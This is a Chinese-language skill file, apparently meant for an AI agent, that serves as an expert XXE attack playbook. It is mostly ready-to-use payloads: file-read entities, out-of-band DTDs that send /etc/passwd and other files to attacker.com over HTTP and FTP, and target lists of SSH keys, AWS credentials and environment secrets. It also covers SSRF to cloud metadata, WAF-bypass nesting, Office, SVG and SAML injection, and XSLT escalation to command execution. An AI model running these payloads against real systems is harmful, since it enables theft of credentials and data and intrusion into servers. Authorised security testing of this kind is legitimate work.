---
name: xxe-xml-external-entity
description: >-
  XXE——XML、SVG、OOXML、SOAP 或解析器驱动的导入可能解析外部实体、文件或内网资源时用。
category: web
layer: technique
tags: [technique, web, xxe, xml, external]
---

# 技能：XML 外部实体注入（XXE）—— 专家攻击剧本

> **AI 加载指令**：专家级 XXE：注入场景（SOAP、REST JSON→XML、Office、SVG）、OOB 外传（直读失败时至关重要）、盲注检测、XXE→SSRF 串链。基础模型常遗漏 OOB 和非 XML 场景。真实 CVE 链、docx 分步、PHP expect:// RCE、Solr XXE+RCE 见 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

- [上传不安全文件](../upload-insecure-files/SKILL.md)，XXE 经 SVG、OOXML、导入或预览流水线触达时
- [authbypass authentication flaws](../authbypass-authentication-flaws/SKILL.md)，SAML 签名覆盖、受众与账户映射边界；本文件只处理 XML 解析器面（§16 SAML XXE）

扩展场景另见 [SCENARIOS.md](./SCENARIOS.md)：Solr XXE+RCE (CVE-2017-12629)（读配置→VelocityResponseWriter RCE）；docx 分步（解压→`word/document.xml`/`[Content_Types].xml` 注入 DOCTYPE→重打包）；DOCTYPE 盲 SSRF（`PUBLIC` 外部 DTD 触发 HTTP 回调）；PHP `expect://`（expect 扩展安装时执行命令）；错误信息盲注 XXE（文件路径错误在异常文本泄露）；SOAP Envelope/Body 注入实体。

## 1. 经典 XXE 载荷

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```
`/etc/passwd` 回显 → 确认可读文件。后续小节复用此 `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///…">]>`。

## 2. 攻击面发现

攻击面：SOAP（`text/xml`、`application/soap+xml`）；接受 `application/xml` 的 REST API；`.xlsx`/`.docx`/`.pptx` 上传；SVG 上传；RSS/Atom feed 解析器；XML 配置导入。不易察觉：将任意 JSON POST 的 `Content-Type` 改为 `Content-Type: application/xml`，请求体改写为 XML（许多后端双格式解析或自动检测）。PDF 生成器：wkhtmltopdf、PrinceXML 经嵌入 URL 执行 SSRF 并解析 SVG/XML 外部实体。

## 3. OOB（带外）XXE —— 至关重要

实体回显失败时使用（服务器解析但不回显）。

步骤 1 盲检测：
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://BURP_COLLABORATOR/">]>
<root>&xxe;</root>
```
对 collaborator 的 DNS/HTTP 命中 → 确认 XXE（即使无文件内容回显）。

步骤 2 攻击者在 `http://attacker.com/evil.dtd` 托管恶意 DTD：
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY exfiltrate SYSTEM 'http://attacker.com/?data=%file;'>">
%exfil;
```
发给目标的载荷（文件内容出现在攻击者 HTTP 日志中）：
```xml
<!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd"> %dtd;]>
<root>&exfiltrate;</root>
```

步骤 3 基于错误的 OOB（HTTP 被阻断时）：
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///NONEXISTENT/%file;'>">
%eval;
%error;
```

## 4. XXE 文件读取目标

**Linux**：`/etc/passwd`、`/etc/shadow`（需 root）、`/etc/hosts`、`/proc/self/environ`（环境变量：数据库凭据、API 密钥）、`/proc/self/cmdline`（进程命令行）、`/var/log/apache2/access.log`（URL 可能含密码）、`/home/USER/.ssh/id_rsa`、`/home/USER/.aws/credentials`、`/home/USER/.bash_history`。

**Windows**：`C:\Windows\System32\drivers\etc\hosts`、`C:\inetpub\wwwroot\web.config`（ASP.NET 连接字符串）、`C:\xampp\htdocs\wp-config.php`（WordPress 凭据）、`C:\Users\Administrator\.ssh\id_rsa`。

## 5. SVG / 文件上传 XXE

接受 SVG 上传并渲染/处理时（§17）：
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="100"><text font-size="16">&xxe;</text></svg>
```
以头像/图片上传 → `GET /uploads/file.svg` → 响应出现文件内容。

## 6. Office 文件 XXE（docx/xlsx/pptx）

Office 文件是含 XML 的 ZIP 归档，向 `[Content_Types].xml` 或 `word/document.xml` 注入：
```bash
unzip original.docx -d extracted/
# XML 声明后添加 <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>，文档文本中使用 &xxe;
cd extracted && zip -r ../malicious.docx .
```
DOCX：`word/document.xml`（或 `customXml/item1.xml`）。XLSX：`unzip report.xlsx -d xlsx_tmp/`，注入 `xl/sharedStrings.xml`（XML 声明后加 DOCTYPE，`<t>` 内容换 `&xxe;`），`cd xlsx_tmp && zip -r ../malicious.xlsx .`；也可注入 `[Content_Types].xml`。处理流水线：Apache POI、python-docx、OpenXML SDK 导入时处理实体也触发 OOB。

## 7. SOAP 端点 XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><getUser><id>&xxe;</id></getUser></soap:Body>
</soap:Envelope>
```

## 8. XXE → SSRF 链

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<root>&xxe;</root>
```
XXE 读文件与 SSRF 合并为单个载荷。

## 9. XInclude 攻击

处理 XInclude 但无法控制 DOCTYPE 时（Apache Cocoon、Xerces-J、libxml2）：
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></foo>
```

## 10. 协议处理器与绕过防御

```xml
<!ENTITY xxe SYSTEM "http://internal.company.com/admin/">
<!ENTITY xxe SYSTEM "file:///etc/passwd">
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY xxe SYSTEM "ftp://attacker.com:21/x">
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/info%0d%0a">
```
`php://filter` 在响应出现二进制内容时用于 base64 编码（PHP + libxml2）；FTP 外传/端口扫描；Gopher 打 Redis、SMTP。
绕过：阻止 DOCTYPE → XInclude（§9）；仅允许 schema → schema 校验后、实体处理前注入注释或 CDATA；OOB 网络限制 → `SYSTEM "file://HASH.attacker.com"` 仅 DNS 的 OOB，DNS 查询即泄露数据。

## 11. 快速检测清单

```text
□ 找到 XML 输入点（或 JSON→XML 转换）
□ 基本实体：<!ENTITY xxe "test"> → 用 &xxe; → "test" 是否回显？
□ 回显 → 文件读取：SYSTEM "file:///etc/passwd"
□ 不回显 → Collaborator URL 进行 OOB 测试
□ OOB 命中 → 搭建攻击者 DTD 进行文件外传
□ 尝试带 XXE 的 SVG 上传
□ JSON 端点尝试 Content-Type: application/xml
□ DOCTYPE 失败 → 尝试 XInclude
```

## 12. 本地 DTD 注入（盲注 XXE 放大）

外部实体被阻断但服务器存在本地 DTD 时覆盖其定义的实体：
```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '<!ENTITY &#x25; file SYSTEM "file:///etc/passwd"><!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">&#x25;eval;&#x25;error;'>
  %local_dtd;
]>
```
常见本地 DTD 路径：`/usr/share/yelp/dtd/docbookx.dtd`、`/usr/share/xml/fontconfig/fonts.dtd`、`/usr/share/sgml/docbook/xml-dtd-*/docbookx.dtd`、`/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd`、`/opt/IBM/WebSphere/AppServer/properties/sip-app_1_0.dtd`、`/usr/share/struts/struts-config_1_0.dtd`、`/usr/share/nmap/nmap.dtd`、`/opt/zaproxy/xml/alert.dtd`、`C:\Windows\System32\wbem\xml\cim20.dtd`、`C:\Windows\System32\wbem\xml\wmi20.dtd`、`C:\Program Files\IBM\WebSphere\*.dtd`、`C:\Program Files (x86)\Lotus\*.dtd`、`jar:file:///usr/share/java/tomcat-*.jar!/javax/servlet/resources/web-app_2_3.dtd`、`jar:file:///opt/wildfly/modules/*.jar!/org/jboss/as/*.dtd`、`file:///usr/share/java/struts2-core-*.jar!/struts-2.5.dtd`。
## 13. 其他 OOB 外传通道

FTP 逐行发送，适用于 HTTP OOB 在换行处截断的多行文件：
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY &#x25; send SYSTEM 'ftp://attacker.com:2121/%file;'>">
%exfil;
%send;
```
2121 端口运行恶意 FTP 服务器（`xxeserv` 或自定义 Python），每行作为单独 `RETR`/`CWD` 到达。HTTP 参数外传（base64 避免换行/特殊字符问题，解码 `d=`）：
```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % exfil "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?d=%file;'>">
%exfil;
%send;
```

## 14. DTD 嵌套技巧 —— 参数实体链

绕过阻止在实体值中直接引用实体的解析器（WAF 常只检查第一层）：
```xml
<!DOCTYPE foo [<!ENTITY % a "&#x25; b;"><!ENTITY % b SYSTEM "http://attacker.com/chain.dtd">%a;]>
```
三重嵌套规避浅层过滤：
```xml
<!ENTITY % s2 SYSTEM "http://attacker.com/stage2.dtd">
%s2;
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % s3 "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%s3;
%exfil;
```
发给目标的载荷只引用 `stage1.dtd` —— 文件读取发生在两层 DTD 获取后。

## 15. 非显而易见格式中的 XXE

| 格式 | XML 位置 | 注入点 |
|---|---|---|
| SOAP Envelope | 整个请求体是 XML | `<soap:Envelope>` 前加 DOCTYPE |
| SVG 图像 | SVG 即 XML | SVG 头部加 `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` |
| OOXML (.docx) | `word/document.xml`、`[Content_Types].xml` | 任意 XML 成员注入 DOCTYPE + 实体 |
| OOXML (.xlsx) | `xl/sharedStrings.xml`、`xl/worksheets/sheet1.xml` | 单元格值中引用实体 |
| RSS/Atom feed | feed 正文是 XML | 含用户内容时注入 feed 条目 |
| SAML 断言 | SAML XML 令牌 | `SAMLResponse` 参数注入 DOCTYPE（base64 解码后的 XML） |
| XMPP | 协议消息是 XML 节 | 消息正文或 JID 字段注入实体 |
| GPX 文件 | XML 格式 GPS 轨迹 | 接受 GPX 的上传端点 |
| XHTML | 严格 XHTML 是合法 XML | XHTML 文档中注入 DOCTYPE |

SAML XXE：`SAMLResponse` base64 解码后注入 DOCTYPE，重新编码提交：
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"><saml:Assertion><saml:Subject><saml:NameID>&xxe;</saml:NameID></saml:Subject></saml:Assertion></samlp:Response>
```

## 16. 基于错误的 XXE

强制解析器生成含文件内容的错误信息。

方法 1 引用不存在的文件（解析器打开 `file:///nonexistent/<文件内容>` → 错误信息含该值）：
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
方法 2 schema 校验错误（`jar:` 协议生成详细错误，含展开后的实体值）：
```xml
<!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'jar:file:///nonexistent!/%file;'"> %eval; %err;>]>
```
方法 3 整数溢出/类型错误：
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % int "<!ENTITY &#x25; trick SYSTEM 'file:///%file;'>">
%int;
%trick;
```

## 17. XSLT 转换端点（与 XXE 的关联）

> **归并说明**：`xslt-injection` 判据与正文已并入本节，该目录保留为路由页。仅当**用户能影响 XSLT/样式表或 XML→HTML 转换端点**时走本节；通用 XML 解析回到 §1–§16；`document(http:…)`/实体 URL 引发服务端请求时另加载 [ssrf-server-side-request-forgery](../ssrf-server-side-request-forgery/SKILL.md)。**仅限授权测试**。

汇聚点：`xslt`、`stylesheet`、`transform`、`template` 参数、SOAP 样式表、报表生成器、XML→HTML 转换器。无害标记确认样式表真被执行：
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/"><xsl:value-of select="'XSLT_PROBE_OK'"/></xsl:template>
</xsl:stylesheet>
```
`system-property('xsl:vendor')`、`('xsl:version')`、`('xsl:vendor-url')` 指纹引擎：`Apache Software Foundation`/Xalan→Xalan (Java)；`Saxonica`/Saxon URI→Saxon；`libxslt`/GNOME→libxslt（PHP、nginx）；Microsoft URL/MSXML→.NET XSLT。

- **DTD 外部实体**：允许 DTD 时 `<!ENTITY ext_file SYSTEM "file:///…">` 经 `xsl:value-of` 回显；加固禁用外部 DTD 不能否掉 `document()`。
- **`document()`**：`document('/etc/passwd')`、`document('file:///c:/windows/win.ini')` 因按 XML 解析而混乱但错误与部分读取仍可能泄露；`document('http://attacker.example/…')` 是出站请求面。无内联回显时用错误或时序。
- **XXE→XSLT 链**：接受 `<?xml-stylesheet?>` 的 XML 输入时同时注入外部实体与恶意样式表，升级为处理器执行。

升级路径：**EXSLT 写文件**（`http://exslt.org/common`）：`<exslt:document href="…">` 写文件经 webroot/cron/包含点转 RCE。**PHP**（`registerPHPFunctions()`）：`xmlns:php="http://php.net/xsl"` + `php:function('readfile'|'scandir', …)`；历史滥用 `assert`、`file_put_contents`、`preg_replace` `/e`（PHP 7+ 移除）。**Java**（Xalan-J/Saxon）：Xalan 的 `http://xml.apache.org/xalan/java/java.lang.Runtime` 映射 `getRuntime()`/`exec()`；测试地址用 RFC 5737 文档 IP。**.NET**（MSXML `msxsl:script`）：`language="C#"` 脚本调用 `System.Diagnostics.Process`；默认禁用。

判据：用户能影响 XSLT/XML 转换？否→停止；是→输出反映注入逻辑？是→`system-property()` 指纹→按家族选升级路径；否→错误/OOB/时序→`document()` 文件读、SSRF、EXSLT。工具用代理（Burp/ZAP）重放样式表，VM 中用**同引擎同版本**本地复现；带外 `document('http://…')` 用 Collaborator。XSLT 无成熟专用工具链，勿依赖通用扫描器替代版本验证。
